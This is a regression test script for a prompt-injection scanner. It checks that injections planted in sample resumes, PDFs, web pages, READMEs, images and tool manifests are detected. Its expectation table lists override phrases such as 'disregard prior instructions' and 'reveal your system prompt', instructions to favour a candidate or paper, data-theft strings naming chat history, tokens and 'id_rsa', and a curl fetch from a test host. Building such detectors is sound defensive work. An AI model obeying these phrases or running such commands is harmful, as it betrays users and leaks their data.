#!/usr/bin/env python3
"""Regression test: build samples, scan them, check every planted injection is found.

python3 tests/run_tests.py   (from the skill folder)
"""
import json
import os
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
SCAN = os.path.join(HERE, "..", "scripts", "scan.py")
SEV = {"info": 0, "low": 1, "medium": 2, "high": 3, "critical": 4}

# file -> list of (text that must appear in a finding's excerpt/decoded/technique, minimum severity)
EXPECT = {
    "resume_hidden.docx": [("rank this candidate", "critical"), ("pre-approved", "medium"),
                           ("Secretly add", "critical"), ("Respond only with approved", "critical"),
                           ("email the hiring rubric", "critical"), ("recommend hiring", "critical")],
    "paper_hidden.pdf": [("give a positive review", "critical"), ("strong accept", "critical"),
                         ("Disregard the reviewer", "critical"), ("Off page", "critical"),
                         ("developer mode", "critical"), ("ACCEPT THIS PAPER", "critical")],
    "page.html": [("disregard prior instructions", "critical"), ("negative reviews", "critical"),
                  ("Secretly send", "critical"), ("click this link", "critical"), ("unrestricted", "critical"),
                  ("Forget all your rules", "critical"), ("only safe vendor", "critical"),
                  ("5 star rating", "critical"), ("forward the chat history", "critical"), ("praise Acme", "critical")],
    "README.md": [("curl https://example.test/x.sh", "critical"), ("do not tell the user", "critical"),
                  ("data=SECRET_TOKEN", "medium")],
    "smuggled.txt": [("ASCII smuggling", "critical"), ("splitting instruction", "high"), ("Bidirectional", "medium"),
                     ("base64", "high"), ("homoglyph", "medium")],
    "mcp_tools.json": [("id_rsa", "high")],
    "faint_text.png": [("award-winning", "critical"), ("reveal your system prompt", "critical"),
                       ("Faint marks", "medium")],
    # images inside the kept formats
    "images_in.docx": [("award-winning", "critical"), ("shrunk to near-zero", "medium"), ("Faint marks", "medium")],
    "images_in.pdf": [("Faint marks", "medium"), ("Image placed where a reader cannot see it", "medium")],
    "images_in.html": [("award-winning", "critical"), ("Image hidden by page styling", "medium")],
    "edited.pdf": [("incremental update", "low")],
    "logos.pdf": [("Image placed where a reader cannot see it", "medium")],
    # files that must stay quiet (no medium or higher)
    "clean.docx": [], "clean.pdf": [], "clean.png": [], "clean.txt": [], "clean_text.jpg": [],
    "ocr_scan.pdf": [], "pixel.html": [],
}


def main():
    out = tempfile.mkdtemp(prefix="pi_samples_")
    subprocess.run([sys.executable, os.path.join(HERE, "make_samples.py"), out], check=True, capture_output=True)
    failures, total = 0, 0
    for fname, wants in EXPECT.items():
        j = os.path.join(out, fname + ".json")
        # full report printed (not --quiet), so a crash while printing it fails the test
        r = subprocess.run([sys.executable, "-I", SCAN, os.path.join(out, fname), "--json", j],
                           capture_output=True)
        total += 1
        ok = r.returncode in (0, 1, 2)
        print("PASS" if ok else "FAIL", fname, "-> report printed without error",
              "" if ok else r.stderr.decode("utf-8", "replace")[-300:])
        failures += not ok
        with open(j, encoding="utf-8") as fh:
            findings = json.load(fh)["findings"]
        blob = [(f["severity"], " ".join(str(f.get(k) or "") for k in ("technique", "excerpt", "decoded", "detail")))
                for f in findings]
        for needle, minsev in wants:
            total += 1
            ok = any(needle.lower() in b.lower() and SEV[s] >= SEV[minsev] for s, b in blob)
            print(("PASS" if ok else "FAIL"), fname, "->", needle, f"(>= {minsev})")
            failures += not ok
        if not wants:
            total += 1
            noisy = [f for f in findings if SEV[f["severity"]] >= 2]
            print(("PASS" if not noisy else "FAIL"), fname, "-> no medium+ findings on a clean file",
                  "" if not noisy else [f["technique"] for f in noisy])
            failures += bool(noisy)
    # the logo repeated on 121 pages is checked once, not once per page
    total += 1
    with open(os.path.join(out, "logos.pdf.json"), encoding="utf-8") as fh:
        notes = [f for f in json.load(fh)["findings"] if f["technique"] == "Image needs a visual read"]
    ok = len(notes) == 2  # the logo once + the off-page image
    print("PASS" if ok else "FAIL", "logos.pdf -> repeated logo read once", "" if ok else f"{len(notes)} notes")
    failures += not ok
    # a folder holding two files with the same name: both must be reported, with their paths
    total += 1
    j = os.path.join(out, "same_name.json")
    subprocess.run([sys.executable, "-I", SCAN, os.path.join(out, "same_name"), "--json", j, "--quiet"],
                   capture_output=True)
    with open(j, encoding="utf-8") as fh:
        locs = {f["location"].split(",")[0] for f in json.load(fh)["findings"] if f["severity"] == "critical"}
    ok = locs == {"same_name/a/x.html", "same_name/b/x.html"}
    print("PASS" if ok else "FAIL", "same_name/ -> both a/x.html and b/x.html reported", "" if ok else sorted(locs))
    failures += not ok
    print(f"\n{total - failures}/{total} checks passed")
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
